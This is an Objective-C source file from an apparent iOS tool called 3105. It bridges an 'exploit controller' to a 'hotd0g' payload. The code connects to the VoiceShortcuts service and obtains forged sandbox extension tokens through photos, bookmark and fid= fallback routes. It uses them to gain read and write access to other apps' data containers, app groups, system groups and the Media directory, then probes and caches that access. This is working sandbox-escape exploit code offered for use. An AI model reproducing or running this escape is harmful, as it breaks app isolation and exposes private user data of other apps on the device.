//
//  hotd0g_bridge.m
//  3105
//
//  Thin adapter between 3105's exploit controller and the hotd0g shim.
//  The shim is the upstream hotd0g payload plus an optional carrier-bookmark
//  override for builds where the hardcoded Mobile Documents path is absent.
//

#import "hotd0g_bridge.h"
#import "Hotd0gShim.h"

#import <Foundation/Foundation.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static char gHotd0gLastError[1024];
static NSLock *gErrorLock;
static NSMutableSet<NSString *> *gGrantedPaths;
static NSLock *gGrantLock;

/// Proof paths are the key to a fast access check. After one foreign app
/// container has been opened, every later status refresh can verify that same
/// metadata file in O(1) instead of walking the whole Application directory.
static NSMutableDictionary<NSString *, NSString *> *gReadProofs;
/// Short negative cache for a failed read probe. The app otherwise checks
/// status several times during one launch (refresh, auto-run, escape start),
/// and each miss walked the root again. A grant clears the entry immediately.
static NSMutableDictionary<NSString *, NSNumber *> *gReadFailureTimes;
static NSLock *gStateLock;
static int gWriteActive = -1;
static NSTimeInterval gWriteCheckedAt = 0;

static void HDErrorInit(void) {
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{ gErrorLock = [NSLock new]; });
}

static void HDStateInit(void) {
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        gReadProofs = [NSMutableDictionary dictionary];
        gReadFailureTimes = [NSMutableDictionary dictionary];
        gStateLock = [NSLock new];
    });
    HDErrorInit();
}

static void HDGrantCacheInit(void) {
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        gGrantedPaths = [NSMutableSet set];
        gGrantLock = [NSLock new];
    });
    HDStateInit();
}

static void HDRecordError(NSString *message) {
    HDErrorInit();
    const char *utf8 = message.UTF8String ?: "unknown hotd0g failure";
    [gErrorLock lock];
    snprintf(gHotd0gLastError, sizeof(gHotd0gLastError), "%s", utf8);
    [gErrorLock unlock];
    NSLog(@"[hotd0g] %@", message);
}

const char *hotd0g_last_error(void) {
    static __thread char copy[1024];
    HDErrorInit();
    [gErrorLock lock];
    memcpy(copy, gHotd0gLastError, sizeof(copy));
    [gErrorLock unlock];
    return copy[0] ? copy : NULL;
}

static void HDClearLastError(void) {
    HDErrorInit();
    [gErrorLock lock];
    gHotd0gLastError[0] = '\0';
    [gErrorLock unlock];
}

int hotd0g_set_carrier_bookmark(const void *bytes, size_t length) {
    if (!bytes || length == 0) {
        hd_set_carrier_bookmark(nil);
        NSLog(@"[hotd0g] carrier bookmark override cleared");
        return 0;
    }
    NSData *data = [NSData dataWithBytes:bytes length:length];
    if (!data.length) {
        HDRecordError(@"carrier bookmark is empty");
        return -1;
    }
    hd_set_carrier_bookmark(data);
    if (hd_carrier_bookmark_valid(data) != 0) {
        hd_set_carrier_bookmark(nil);
        HDRecordError(@"selected bookmark is not a usable NSURL bookmark; choose a folder or file in Files");
        return -1;
    }
    NSLog(@"[hotd0g] carrier bookmark override set (%lu bytes, kind=%d)",
          (unsigned long)length, hd_carrier_kind());
    return 0;
}

int hotd0g_carrier_kind(void) {
    return hd_carrier_kind();
}

static NSString *HDDetailFromGrant(NSDictionary *result) {
    NSString *detail = result[@"detail"];
    if (detail.length) return detail;
    detail = result[@"error"];
    if (detail.length) return detail;
    NSString *state = result[@"state"];
    NSString *url = result[@"url"];
    NSString *expected = result[@"expectedPath"];
    if (state.length || url.length || expected.length) {
        return [NSString stringWithFormat:@"state=%@ url=%@ expected=%@",
                state ?: @"?", url ?: @"?", expected ?: @"?"];
    }
    NSNumber *stage = result[@"stage"];
    if (stage) return [NSString stringWithFormat:@"stage=%@", stage];
    return @"no detail";
}

/// hd_photos_grant already resolves, forges, consumes and verifies the token.
/// A success here means the process can open the target path afterwards.
/// Opening the metadata plist requires the exact same sandbox extension as
/// reading the container, but costs one syscall instead of a directory walk.
static BOOL HDMetadataReadable(NSString *container) {
    if (container.length == 0) return NO;
    NSString *metadata = [container stringByAppendingPathComponent:
        @".com.apple.mobile_container_manager.metadata.plist"];
    int fd = open(metadata.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

static NSString *HDRootForPath(NSString *path) {
    static NSArray<NSString *> *roots;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        roots = @[
            @"/private/var/mobile/Containers/Data/Application",
            @"/private/var/mobile/Containers/Shared/AppGroup",
            @"/private/var/mobile/Containers/Shared/SystemGroup",
            @"/private/var/mobile/Containers/Data/PluginKitPlugin",
            @"/private/var/mobile/Containers/Data/System",
            @"/private/var/mobile/Media",
        ];
    });
    for (NSString *root in roots) {
        if ([path isEqualToString:root] ||
            [path hasPrefix:[root stringByAppendingString:@"/"]]) {
            return root;
        }
    }
    return nil;
}

static NSString *HDReadProofForRoot(NSString *root) {
    HDStateInit();
    [gStateLock lock];
    NSString *proof = gReadProofs[root];
    [gStateLock unlock];
    return proof;
}

static void HDSetReadProof(NSString *root, NSString *path) {
    if (root.length == 0 || path.length == 0) return;
    HDStateInit();
    [gStateLock lock];
    gReadProofs[root] = path;
    [gReadFailureTimes removeObjectForKey:root];
    [gStateLock unlock];
}

static void HDClearReadProof(NSString *root) {
    if (root.length == 0) return;
    HDStateInit();
    [gStateLock lock];
    [gReadProofs removeObjectForKey:root];
    [gStateLock unlock];
}

static void HDClearReadProofs(void) {
    HDStateInit();
    [gStateLock lock];
    [gReadProofs removeAllObjects];
    [gReadFailureTimes removeAllObjects];
    gWriteActive = -1;
    gWriteCheckedAt = 0;
    [gStateLock unlock];
}

static BOOL HDReadFailureIsFresh(NSString *root) {
    if (root.length == 0) return NO;
    HDStateInit();
    [gStateLock lock];
    NSNumber *checkedAt = gReadFailureTimes[root];
    BOOL fresh = checkedAt &&
        [NSDate timeIntervalSinceReferenceDate] - checkedAt.doubleValue < 1.0;
    [gStateLock unlock];
    return fresh;
}

static void HDNoteReadFailure(NSString *root) {
    if (root.length == 0) return;
    HDStateInit();
    [gStateLock lock];
    gReadFailureTimes[root] = @([NSDate timeIntervalSinceReferenceDate]);
    [gStateLock unlock];
}

static void HDClearReadFailure(NSString *root) {
    if (root.length == 0) return;
    HDStateInit();
    [gStateLock lock];
    [gReadFailureTimes removeObjectForKey:root];
    [gStateLock unlock];
}

static void HDNoteReadProof(NSString *path) {
    if (!HDMetadataReadable(path)) return;
    NSString *root = HDRootForPath(path);
    if (root.length == 0) return;
    HDSetReadProof(root, path);
}

/// Do not start an inode lookup for an optional root that is plainly absent.
/// If the parent cannot be listed, assume it may exist and let the grant run.
static BOOL HDPathEntryMayExist(NSString *path) {
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) return YES;
    NSString *parent = [path stringByDeletingLastPathComponent];
    if (parent.length == 0 || [parent isEqualToString:path]) return YES;
    NSArray<NSString *> *entries =
        [[NSFileManager defaultManager] contentsOfDirectoryAtPath:parent error:nil];
    if (entries.count == 0) return YES;
    return [entries containsObject:path.lastPathComponent];
}

static int HDGrantPath(NSString *path) {
    if (path.length == 0) {
        HDRecordError(@"empty grant path");
        return -1;
    }

    NSDictionary *result = hd_photos_grant(path);
    if (![result[@"ok"] boolValue]) {
        // The bookmark route is cheap when it works (one resolve, no inode
        // walk), so try it before the fid= fallback. Both routes are bounded;
        // a missing path is rejected before any sweep starts.
        NSLog(@"[hotd0g] photos route failed for %@ (%@); trying bookmark route",
              path, HDDetailFromGrant(result));
        NSDictionary *bookmark = hd_grant(path);
        if ([bookmark[@"ok"] boolValue]) {
            result = bookmark;
        } else {
            NSLog(@"[hotd0g] bookmark route failed for %@ (%@); trying fid= route",
                  path, HDDetailFromGrant(bookmark));
            NSDictionary *fid = hd_fid_grant(path);
            if ([fid[@"ok"] boolValue]) {
                result = fid;
            } else {
                NSLog(@"[hotd0g] fid= route failed for %@ (%@)",
                      path, HDDetailFromGrant(fid));
                result = fid;
            }
        }
    }
    BOOL ok = [result[@"ok"] boolValue];
    NSString *tokenClass = result[@"tokenClass"] ?: @"none";
    NSString *resolved = result[@"resolvedPath"] ?: result[@"url"] ?: result[@"resolved"] ?: @"";
    NSLog(@"[hotd0g] grant %@ -> %@ (token=%@, resolved=%@)",
          path, ok ? @"ok" : @"failed", tokenClass, resolved);

    if (!ok) {
        HDRecordError([NSString stringWithFormat:@"grant %@ failed: %@",
                       path, HDDetailFromGrant(result)]);
        return -1;
    }
    HDNoteReadProof(path);
    HDClearReadFailure(HDRootForPath(path));
    HDStateInit();
    [gStateLock lock];
    gWriteActive = -1;
    gWriteCheckedAt = 0;
    [gStateLock unlock];
    return 0;
}

/// A cached grant can outlive the sandbox extension it represents. Checking
/// that the path is still listable/readable lets the bridge drop a stale cache
/// entry and request a fresh token instead of trusting it forever.
static BOOL HDPathReachable(NSString *path) {
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) return NO;
    if (!S_ISDIR(st.st_mode)) return access(path.fileSystemRepresentation, R_OK) == 0;
    if (HDMetadataReadable(path)) return YES;
    // Opening the directory proves listability without reading all entries.
    DIR *dir = opendir(path.fileSystemRepresentation);
    if (!dir) return NO;
    closedir(dir);
    return YES;
}

int hotd0g_grant_path(const char *rawPath) {
    if (!rawPath || rawPath[0] != '/') {
        HDRecordError(@"hotd0g_grant_path needs an absolute path");
        return -1;
    }

    @autoreleasepool {
        NSString *path = [NSString stringWithUTF8String:rawPath];
        if (path.length == 0) {
            HDRecordError(@"path is not valid UTF-8");
            return -1;
        }
        // Cache per-container grants: resolving the same app/group repeatedly
        // must not consume a new extension or reconnect to VoiceShortcuts.
        HDGrantCacheInit();
        [gGrantLock lock];
        if ([gGrantedPaths containsObject:path]) {
            if (HDPathReachable(path)) {
                [gGrantLock unlock];
                return 0;
            }
            [gGrantedPaths removeObject:path];
            NSLog(@"[hotd0g] cached grant is stale for %@; requesting a new one", path);
        }
        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            [gGrantLock unlock];
            HDRecordError([NSString stringWithFormat:
                           @"VoiceShortcuts connect failed after %@ attempt(s): %@",
                           connection[@"attempts"] ?: @0,
                           connection[@"error"] ?: @"unknown"]);
            return -1;
        }
        int result = HDGrantPath(path);
        if (result == 0) {
            [gGrantedPaths addObject:path];
            HDNoteReadProof(path);
        }
        [gGrantLock unlock];
        return result;
    }
}

static BOOL HDWriteProbe(NSString *directory) {
    if (directory.length == 0) return NO;
    NSString *name = [NSString stringWithFormat:@".3105-sbx-probe-%d-%@",
                      getpid(), NSUUID.UUID.UUIDString];
    NSString *path = [directory stringByAppendingPathComponent:name];
    const char *raw = path.fileSystemRepresentation;
    int fd = raw ? open(raw, O_RDWR | O_CREAT | O_EXCL | O_CLOEXEC, 0600) : -1;
    if (fd < 0) return NO;
    const uint8_t byte = 0x31;
    uint8_t readBack = 0;
    BOOL ok = write(fd, &byte, 1) == 1
        && lseek(fd, 0, SEEK_SET) == 0
        && read(fd, &readBack, 1) == 1
        && readBack == byte;
    close(fd);
    unlink(raw);
    return ok;
}

/// Some container root directories are not writable themselves even when the
/// sandbox extension covers every child. Try the root first, then one existing
/// child directory so the probe measures real access instead of POSIX mode bits.
static BOOL HDProbeRootOrChild(NSString *root) {
    if (HDWriteProbe(root)) return YES;
    NSArray<NSString *> *entries =
        [[NSFileManager defaultManager] contentsOfDirectoryAtPath:root error:nil];
    NSString *ownContainer = [NSHomeDirectory() lastPathComponent];
    NSUInteger examined = 0;
    for (NSString *entry in entries) {
        if (examined++ >= 64) break;
        if (entry.length == 0 || [entry hasPrefix:@"."]) continue;
        // The app's own container is always writable; probing it would report
        // sandbox access even when no foreign container can be reached.
        if ([entry isEqualToString:ownContainer]) continue;
        NSString *child = [root stringByAppendingPathComponent:entry];
        BOOL isDirectory = NO;
        if (![[NSFileManager defaultManager] fileExistsAtPath:child isDirectory:&isDirectory]
            || !isDirectory) {
            continue;
        }
        if (HDWriteProbe(child)) return YES;
    }
    return NO;
}

/// A cleared proof does not mean the grants are gone. If this process already
/// granted an individual container, verify that one path and republish it as
/// the root proof instead of scanning the directory again. tryLock avoids a
/// deadlock when a caller already owns the grant cache.
static BOOL HDTryProofFromGrantCache(NSString *root) {
    HDGrantCacheInit();
    NSArray<NSString *> *snapshot = nil;
    if (![gGrantLock tryLock]) return NO;
    snapshot = [gGrantedPaths allObjects];
    [gGrantLock unlock];

    NSUInteger examined = 0;
    for (NSString *candidate in snapshot) {
        if (examined++ >= 64) break;
        if (![HDRootForPath(candidate) isEqualToString:root]) continue;
        if (HDMetadataReadable(candidate)) {
            HDSetReadProof(root, candidate);
            return YES;
        }
    }
    return NO;
}

/// Walk only as far as needed for one readable metadata plist. Using readdir
/// directly avoids allocating an array with every container/file name under a
/// root that can hold thousands of entries.
static BOOL HDScanForReadProof(NSString *root) {
    DIR *dir = opendir(root.fileSystemRepresentation);
    if (!dir) return NO;
    NSString *ownContainer = [NSHomeDirectory() lastPathComponent];
    NSUInteger examined = 0;
    BOOL found = NO;
    struct dirent *entry;
    while ((entry = readdir(dir)) != NULL) {
        const char *name = entry->d_name;
        if (name[0] == '\0') continue;
        if (name[0] == '.' &&
            (name[1] == '\0' || (name[1] == '.' && name[2] == '\0'))) continue;
        if (examined++ >= 256) break;
        if (name[0] == '.') continue;
        NSString *childName = [NSString stringWithUTF8String:name];
        if (childName.length == 0 || [childName isEqualToString:ownContainer]) continue;
        NSString *child = [root stringByAppendingPathComponent:childName];
        if (HDMetadataReadable(child)) {
            HDSetReadProof(root, child);
            found = YES;
            break;
        }
    }
    closedir(dir);
    return found;
}

/// Read access is enough for the container browser. Listing the root alone is
/// not proof because the directory index may stay visible; opening a foreign
/// container's metadata plist is. The proof path is kept per root so repeat
/// checks cost one open() instead of a full directory walk.
static BOOL HDReadProbe(NSString *root) {
    NSString *proof = HDReadProofForRoot(root);
    if (proof.length && HDMetadataReadable(proof)) return YES;
    if (proof.length) HDClearReadProof(root);
    if (HDReadFailureIsFresh(root)) return NO;
    if (HDTryProofFromGrantCache(root)) return YES;
    BOOL readable = HDScanForReadProof(root);
    if (readable) {
        HDClearReadFailure(root);
    } else {
        HDNoteReadFailure(root);
    }
    return readable;
}

static BOOL HDAppContainersReadable(void) {
    return HDReadProbe(@"/private/var/mobile/Containers/Data/Application");
}

/// Write probing is intentionally cached for a short interval. A failed write
/// probe on an unsupported build otherwise walks the same 64 containers on
/// every foreground refresh.
static BOOL HDAppContainersWritable(void) {
    HDStateInit();
    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    [gStateLock lock];
    // A confirmed write stays valid for a couple of seconds; a negative probe
    // is kept longer so a read-only build does not retry 64 containers on
    // every status refresh.
    NSTimeInterval ttl = gWriteActive == 1 ? 2.0 : 5.0;
    if (gWriteActive >= 0 && now - gWriteCheckedAt < ttl) {
        BOOL cached = gWriteActive == 1;
        [gStateLock unlock];
        return cached;
    }
    [gStateLock unlock];

    BOOL writable = HDProbeRootOrChild(@"/private/var/mobile/Containers/Data/Application");

    [gStateLock lock];
    gWriteActive = writable ? 1 : 0;
    gWriteCheckedAt = now;
    [gStateLock unlock];
    return writable;
}

static BOOL HDAppContainersActive(void) {
    // Reading is the hard requirement for browsing. Write access is a
    // separate capability because patch apply needs it.
    return HDAppContainersReadable();
}

static BOOL HDAppGroupsActive(void) {
    NSString *groups = @"/private/var/mobile/Containers/Shared/AppGroup";
    if (!HDPathEntryMayExist(groups)) return NO;
    return HDReadProbe(groups) || HDProbeRootOrChild(groups);
}

static void HDGrantCacheReset(void) {
    HDGrantCacheInit();
    [gGrantLock lock];
    [gGrantedPaths removeAllObjects];
    [gGrantLock unlock];
    HDClearReadProofs();
}

/// Grants every root once. The lock is held across the IPC call so two
/// threads cannot consume two extensions for the same root at the same time.
static NSUInteger HDGrantRoots(NSArray<NSString *> *roots, NSUInteger *attemptedOut) {
    NSUInteger granted = 0;
    NSUInteger attempted = 0;
    for (NSString *path in roots) {
        if (!HDPathEntryMayExist(path)) {
            NSLog(@"[hotd0g] skipping absent root %@", path);
            continue;
        }
        attempted++;
        [gGrantLock lock];
        if ([gGrantedPaths containsObject:path]) {
            if (HDPathReachable(path)) {
                [gGrantLock unlock];
                granted++;
                continue;
            }
            [gGrantedPaths removeObject:path];
        }
        int result = HDGrantPath(path);
        if (result == 0) {
            [gGrantedPaths addObject:path];
            granted++;
        }
        [gGrantLock unlock];
    }
    if (attemptedOut) *attemptedOut = attempted;
    return granted;
}

/// The root token usually covers every child, but some iOS builds hand out a
/// token that only resolves one level. When the aggregate probe still fails,
/// grant a small sample of real app containers directly and re-probe.
static NSUInteger HDGrantContainerSample(NSString *root, NSUInteger limit) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray<NSString *> *entries = [fm contentsOfDirectoryAtPath:root error:nil];
    NSString *ownContainer = [NSHomeDirectory() lastPathComponent];
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    for (NSString *entry in entries) {
        if (candidates.count >= 32) break;
        if (entry.length == 0 || [entry hasPrefix:@"."]) continue;
        if ([entry isEqualToString:ownContainer]) continue;
        if (![[NSUUID alloc] initWithUUIDString:entry]) continue;
        NSString *child = [root stringByAppendingPathComponent:entry];
        BOOL isDirectory = NO;
        if (![fm fileExistsAtPath:child isDirectory:&isDirectory] || !isDirectory) {
            continue;
        }
        [candidates addObject:child];
    }
    // Live containers are modified more recently than leftovers from
    // uninstalled apps, so try those first.
    [candidates sortUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        NSDate *da = [fm attributesOfItemAtPath:a error:nil][NSFileModificationDate];
        NSDate *db = [fm attributesOfItemAtPath:b error:nil][NSFileModificationDate];
        if (!da) da = NSDate.distantPast;
        if (!db) db = NSDate.distantPast;
        return [db compare:da];
    }];

    NSUInteger attempted = 0;
    NSUInteger granted = 0;
    for (NSString *child in candidates) {
        if (attempted >= limit) break;
        attempted++;
        [gGrantLock lock];
        if (![gGrantedPaths containsObject:child]) {
            if (HDGrantPath(child) == 0) {
                [gGrantedPaths addObject:child];
                granted++;
            }
        }
        [gGrantLock unlock];
        if (HDAppContainersReadable() || HDAppContainersWritable()) break;
    }
    return granted;
}

int hotd0g_access_active(void) {
    return HDAppContainersActive() ? 1 : 0;
}

int hotd0g_write_active(void) {
    return HDAppContainersWritable() ? 1 : 0;
}

int hotd0g_access_flags(void) {
    if (HDAppContainersReadable()) return 1;
    if (HDAppContainersWritable()) return 2;
    return 0;
}

void hotd0g_invalidate_access_cache(void) {
    // Keep the read proof: HDReadProbe re-opens it before trusting it, so a
    // stale path is dropped after one syscall. Clearing it here forced a
    // fresh 256-entry scan after every escape/status refresh.
    HDStateInit();
    [gStateLock lock];
    [gReadFailureTimes removeAllObjects];
    gWriteActive = -1;
    gWriteCheckedAt = 0;
    [gStateLock unlock];
}

int hotd0g_escape(void) {
    static NSLock *escapeLock = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        escapeLock = [NSLock new];
    });

    [escapeLock lock];
    @autoreleasepool {
        HDClearLastError();

        // A write-only result from a previous call is not enough for the
        // browser, so only a readable root lets us skip the work.
        if (HDAppContainersReadable()) {
            NSLog(@"[hotd0g] sandbox read access already active; skipping escape");
            [escapeLock unlock];
            return 0;
        }

        NSDictionary *connection = hd_connect();
        if (![connection[@"ok"] boolValue]) {
            HDRecordError([NSString stringWithFormat:
                @"VoiceShortcuts connect failed after %@ attempt(s): %@",
                connection[@"attempts"] ?: @0,
                connection[@"error"] ?: @"unknown"]);
            [escapeLock unlock];
            return -1;
        }
        NSLog(@"[hotd0g] connected (control=%@, realProtocol=%@, attempts=%@, recovered=%@)",
              connection[@"control"] ?: @"?",
              [connection[@"protocolReal"] boolValue] ? @"yes" : @"no",
              connection[@"attempts"] ?: @0,
              [connection[@"recovered"] boolValue] ? @"yes" : @"no");

        // These are the roots 3105 browses. Each grant is independent: a missing
        // optional root must not discard the grants that already landed.
        NSArray<NSString *> *roots = @[
            @"/private/var/mobile/Containers/Data/Application",
            @"/private/var/mobile/Containers/Shared/AppGroup",
            @"/private/var/mobile/Containers/Shared/SystemGroup",
            @"/private/var/mobile/Containers/Data/PluginKitPlugin",
            @"/private/var/mobile/Containers/Data/System",
            @"/private/var/mobile/Media",
        ];

        HDGrantCacheInit();
        // A false write result cached before the grants must not hide access
        // obtained by this escape. Read proofs are cheap to rebuild.
        HDClearReadProofs();
        NSUInteger attempted = 0;
        NSUInteger granted = HDGrantRoots(roots, &attempted);
        NSUInteger extraGrants = 0;
        BOOL readable = HDAppContainersReadable();
        BOOL writable = HDAppContainersWritable();

        if (!readable && !writable) {
            // A cached grant can outlive a torn-down XPC connection. Clear it
            // and retry once instead of reporting a permanent failure.
            NSLog(@"[hotd0g] first grant pass unverified; clearing cache and retrying");
            HDGrantCacheReset();
            granted = HDGrantRoots(roots, &attempted);
            readable = HDAppContainersReadable();
            writable = HDAppContainersWritable();
        }

        if (!readable && !writable) {
            NSLog(@"[hotd0g] root tokens unverified; trying per-container grants");
            extraGrants += HDGrantContainerSample(@"/private/var/mobile/Containers/Data/Application", 4);
            readable = HDAppContainersReadable();
            writable = HDAppContainersWritable();
        }

        BOOL groups = HDAppGroupsActive();
        NSLog(@"[hotd0g] roots=%lu/%lu extra=%lu, app-data read=%@, app-data write=%@, app-group access=%@, carrier=%d",
              (unsigned long)granted, (unsigned long)attempted,
              (unsigned long)extraGrants,
              readable ? @"ok" : @"failed", writable ? @"ok" : @"failed",
              groups ? @"ok" : @"unavailable", hd_carrier_kind());

        if (!readable && !writable) {
            HDRecordError([NSString stringWithFormat:
                @"escape finished with %lu/%lu roots and %lu extra grants but no app container is readable or writable",
                (unsigned long)granted, (unsigned long)attempted,
                (unsigned long)extraGrants]);
            [escapeLock unlock];
            return -1;
        }

        [escapeLock unlock];
        return 0;
    }
}
